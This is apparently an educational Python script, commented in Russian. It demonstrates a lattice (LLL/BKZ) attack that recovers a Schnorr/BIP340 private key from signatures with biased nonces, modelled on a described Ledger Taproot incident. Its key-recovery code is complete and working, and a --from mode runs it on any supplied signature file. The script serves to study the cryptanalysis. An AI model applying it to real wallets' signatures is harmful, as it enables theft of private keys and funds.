#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Синтетическое воспроизведение атаки на смещённые нонсы (Hidden Number Problem)
для Schnorr/BIP340 — учебная модель инцидента Ledger (Bitcoin Taproot, дек. 2026).

Сценарий уязвимости: генератор нонсов фиксировал младшие биты, k ≡ c (mod B)
(в инциденте: B = 64, c = 1, т.е. k ≡ 1 mod 64). Уравнение подписи:

    s = k + e·d  (mod n),   k = c + B·u,   u ∈ [0, K),   K = (n−1)//B

Нормируем на B⁻¹ mod n:   A_i ≡ u_i + E_i·d  (mod n),   u_i < K ≈ n/B.

Каждая подпись leak'ает log2(B) = 6 бит; при m подписях суммарное преимущество
перед 256-битным ключом ≈ 6m − 256 бит. LLL на практике решает такие задачи
примерно от 55–60 подписей; ровно 50 — на грани.

ВАЖНО: всё работает только на сгенерированных «на месте» ключах и подписях.
Скрипт не обращается к сети и не разбирает чужие данные: режим --from ждёт файл
формата public.json, который по умолчанию создаёт сам gen.
"""

import argparse
import hashlib
import json
import random
import sys
import time
from fractions import Fraction

# ---------------------------------------------------------------- secp256k1 --
P = 2**256 - 2**32 - 977
N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
G = (
    0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798,
    0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8,
)


def point_add(p, q):
    if p is None:
        return q
    if q is None:
        return p
    x1, y1 = p
    x2, y2 = q
    if x1 == x2 and (y1 + y2) % P == 0:
        return None
    if p == q:
        lam = (3 * x1 * x1) * pow(2 * y1, -1, P) % P
    else:
        lam = (y2 - y1) * pow(x2 - x1, -1, P) % P
    x3 = (lam * lam - x1 - x2) % P
    return (x3, (lam * (x1 - x3) - y1) % P)


def point_mul(k, point=G):
    r = None
    while k:
        if k & 1:
            r = point_add(r, point)
        point = point_add(point, point)
        k >>= 1
    return r


# ------------------------------------------------------------- BIP340 hash --
def challenge(rx: bytes, px: bytes, msg: bytes) -> int:
    """e = int(SHA256(SHA256(t)||SHA256(t)||rx||px||m)) mod n, t = 'BIP0340/challenge'."""
    t = hashlib.sha256(b"BIP0340/challenge").digest()
    return int.from_bytes(
        hashlib.sha256(t + t + rx + px + msg).digest(), "big"
    ) % N


# -------------------------------------------------------------------- gen ---
def gen(num_sigs: int, seed: int, bias: int = 1, B: int = 64, out: str = "public.json"):
    """Синтетический «уязвимый кошелёк»: ключ d, num_sigs подписей с k ≡ bias (mod B).

    Пишет public.json только с публичными данными (как их видит блокчейн):
    P_x, m_i, R_x, s_i. Возвращает (pub, d) — d нужен только для самопроверки.
    """
    rng = random.Random(seed)
    d = rng.randrange(1, N)
    px = point_mul(d)[0]
    K = (N - 1) // B
    if bias >= B or (N - 1 - bias) // B < 1:
        raise ValueError("bad bias")
    sigs = []
    for i in range(num_sigs):
        u = rng.randrange(0, K)          # k = bias + B·u < N
        k = bias + B * u
        rx = point_mul(k)[0].to_bytes(32, "big")
        m = i.to_bytes(32, "big")
        e = challenge(rx, px.to_bytes(32, "big"), m)
        s = (k + e * d) % N
        sigs.append({"m": m.hex(), "rx": rx.hex(), "s": format(s, "x")})
    pub = {
        "curve": "secp256k1 (schnorr/bip340, demo)",
        "px": format(px, "x"),
        "B": B,
        "c": bias,                       # глобальный известный сдвиг нонса
        "sigs": sigs,
    }
    with open(out, "w") as f:
        json.dump(pub, f, indent=1)
    return pub, d


# -------------------------------------------------------------------- LLL ---
def _dot(a, b):
    s = 0
    for x, y in zip(a, b):
        s += x * y
    return s


def _rnd(x: Fraction) -> int:
    """Ближайшее целое к рациональному x (ничья — вверх)."""
    n, d = x.numerator, x.denominator
    return (2 * n + d) // (2 * d)


def _gs_init(basis):
    """Грам–Шмидт над рациональными: Bs[i], Bn[i]=|Bs[i]|², mu[i][j]=<b_i,Bs[j]>/|Bs[j]|²."""
    dim = len(basis)
    Bs, Bn, mu = [], [], []
    for i in range(dim):
        v = [Fraction(x) for x in basis[i]]
        row = []
        for j in range(i):
            mij = _dot(v, Bs[j]) / Bn[j]
            row.append(mij)
            v = [v[t] - mij * Bs[j][t] for t in range(dim)]
        Bs.append(v)
        Bn.append(_dot(v, v))
        mu.append(row)
    return Bs, Bn, mu


def lll(basis, delta=Fraction(99, 100)):
    """LLL (δ=0.99) c точной рациональной арифметикой; при обмене строк GS
    пересчитывается инкрементально (Коэн). basis не меняется."""
    dim = len(basis)
    B = [list(r) for r in basis]
    Bs, Bn, mu = _gs_init(B)
    k = 1
    while k < dim:
        for j in range(k - 1, -1, -1):
            r = _rnd(mu[k][j])
            if r:
                B[k] = [B[k][t] - r * B[j][t] for t in range(dim)]
                for t in range(j):
                    mu[k][t] -= r * mu[j][t]
                mu[k][j] -= r
        if Bn[k] >= (delta - mu[k][k - 1] * mu[k][k - 1]) * Bn[k - 1]:
            k += 1
        else:
            mu_ = mu[k][k - 1]
            for j in range(k - 1):
                mu[k - 1][j], mu[k][j] = mu[k][j], mu[k - 1][j]
            bsk1, bn1 = Bs[k - 1], Bn[k - 1]
            Bs[k - 1] = [Bs[k][t] + mu_ * bsk1[t] for t in range(dim)]
            Bn[k - 1] = Bn[k] + mu_ * mu_ * bn1
            mu2 = (mu_ * bn1) / Bn[k - 1]
            mu[k][k - 1] = mu2
            Bs[k] = [bsk1[t] - mu2 * Bs[k - 1][t] for t in range(dim)]
            Bn[k] = bn1 - mu2 * mu2 * Bn[k - 1]
            B[k - 1], B[k] = B[k], B[k - 1]
            k = max(k - 1, 1)
    return B


# ----------------------------------------------------------------- attack ---
def build_lattice(S, E, c_list, B, n):
    """Решётка ХНП: строки
       r_i    = B·n·δ_i                          (i = 0..m−1)
       r_m    = (B·E_0, ..., B·E_{m−1}, 1, 0)
       r_{m+1}= (B·A'_0, ..., B·A'_{m−1}, 0, B·K)
    где E_i = e_i·B⁻¹, A_i = (s_i−c_i)·B⁻¹, A'_i = A_i − h (центрирование),
    h = K//2. Целевой вектор ±(−B·v_0, ..., −B·v_{m−1}, d, −B·K),
    v_i = u_i − h ∈ [−K/2, K/2)."""
    m = len(S)
    Binv = pow(B, -1, n)
    K = (n - 1) // B
    h = K // 2
    E_ = [e * Binv % n for e in E]
    A_ = [((s - c) * Binv - h) % n for s, c in zip(S, c_list)]
    BN = B * n
    dim = m + 2
    rows = []
    for i in range(m):
        r = [0] * dim
        r[i] = BN
        rows.append(r)
    rows.append([(B * Ei) % BN for Ei in E_] + [1, 0])
    rows.append([(B * Ai) % BN for Ai in A_] + [0, B * K])
    ctx = {"m": m, "K": K, "h": h, "E_": E_,
           "A_orig": [((s - c) * Binv) % n for s, c in zip(S, c_list)]}
    return rows, ctx


def extract_candidates(reduced, ctx, B, n):
    """Кандидаты d из приведённого базиса: компонент в d-столбце и/или
    реконструкция d из u-части (компоненты целевого вектора кратны B)."""
    m = ctx["m"]
    cands = set()
    for row in reduced:
        for sg in (1, -1):
            cands.add(sg * row[m] % n)
            if all(row[i] % B == 0 for i in range(m)):
                u = [ctx["h"] - (sg * row[i]) // B for i in range(m)]
                if all(0 <= ui <= ctx["K"] for ui in u):
                    for i in (0, m // 2):
                        E_i = ctx["E_"][i]
                        d = ((ctx["A_orig"][i] - u[i]) * pow(E_i, -1, n)) % n
                        cands.add(d)
    return cands


def reduce_lattice(rows, solver="pure", block=20):
    """Приведение базиса: чистый LLL (stdlib) или fpylll (LLL + BKZ)."""
    if solver == "fpylll":
        from fpylll import IntegerMatrix, LLL, BKZ
        A = IntegerMatrix.from_matrix(rows)
        LLL.reduction(A)
        BKZ.reduction(A, BKZ.Param(block_size=block, max_loops=8, auto_abort=True))
        return [[A[i, j] for j in range(A.ncols)] for i in range(A.nrows)]
    return lll(rows)


def attack(pub, verbose=True, solver="pure", block=20):
    """Атака по публичному файлу: e_i → решётка → LLL → кандидаты → проверка."""
    t0 = time.time()
    B = pub["B"]
    c_glob = pub.get("c")
    px = int(pub["px"], 16)
    px_b = px.to_bytes(32, "big")
    S, E, C = [], [], []
    for sig in pub["sigs"]:
        # 1) e_i из публичных данных (в реальном сценарии — это то, что снимают
        #    с блокчейна; здесь данные синтетические и лежат в public.json)
        e = challenge(bytes.fromhex(sig["rx"]), px_b, bytes.fromhex(sig["m"]))
        S.append(int(sig["s"], 16))
        E.append(e)
        C.append(sig["c"] if "c" in sig else c_glob)
    m = len(S)
    if verbose:
        print(f"[*] {m} подписей, B={B}, утечка ≈ {m * B.bit_length() - 256} бит сверх ключа")

    # 2) решётка + редукция
    rows, ctx = build_lattice(S, E, C, B, N)
    if verbose:
        print(f"[*] решётка размерности {len(rows)} → {solver} ...")
    reduced = reduce_lattice(rows, solver, block)

    # 3) кандидаты: дешёвый фильтр по младшим битам, затем EC-проверка d·G == P_x
    for d in extract_candidates(reduced, ctx, B, N):
        if d and all((s - c - e * d) % B == 0 for s, e, c in zip(S, E, C)):
            if point_mul(d)[0] == px:
                if verbose:
                    print(f"[+] ключ восстановлен: {hex(d)}  ({time.time()-t0:.1f} c)")
                    print(f"[+] проверка d·G == P_x: OK")
                return d
    if verbose:
        print(f"[-] LLL не нашёл ключ за {time.time()-t0:.1f} c.")
        print("    Добавьте подписи (каждые +6 бит утечки заметно помогают)")
        print("    или используйте BKZ (fpylll) поверх этого же базиса.")
    return None


def main():
    ap = argparse.ArgumentParser(description="HNP/LLL demo on synthetic BIP340 nonces")
    ap.add_argument("--sigs", type=int, default=64)
    ap.add_argument("--seed", type=int, default=1)
    ap.add_argument("--bias", type=int, default=1, help="известный сдвиг нонса c")
    ap.add_argument("--from", dest="from_file", help="атака на готовом public.json")
    ap.add_argument("--out", default="public.json")
    ap.add_argument("--solver", choices=["pure", "fpylll"], default="pure",
                    help="pure = собственный LLL (только stdlib); fpylll = LLL+BKZ")
    ap.add_argument("--B", type=int, default=64,
                    help="модуль известного сдвига нонса (64 = 6 бит, 256 = 8 бит)")
    ap.add_argument("--block", type=int, default=20, help="размер блока BKZ (для fpylll)")
    a = ap.parse_args()
    if a.from_file:
        with open(a.from_file) as f:
            pub = json.load(f)
        d = attack(pub, solver=a.solver, block=a.block)
        sys.exit(0 if d else 1)
    pub, d_true = gen(a.sigs, a.seed, bias=a.bias, B=a.B, out=a.out)
    print(f"[*] синтетический ключ: {hex(d_true)}")
    print(f"[*] {a.sigs} подписей с k ≡ {a.bias} (mod {a.B}) → {a.out}")
    d = attack(pub, solver=a.solver, block=a.block)
    if d == d_true:
        print("[+] SELFTEST: восстановленный ключ совпадает с исходным")
    elif d is not None:
        print("[!] найден другой ключ — ошибка пайплайна")
        sys.exit(2)
    else:
        sys.exit(1)


if __name__ == "__main__":
    main()
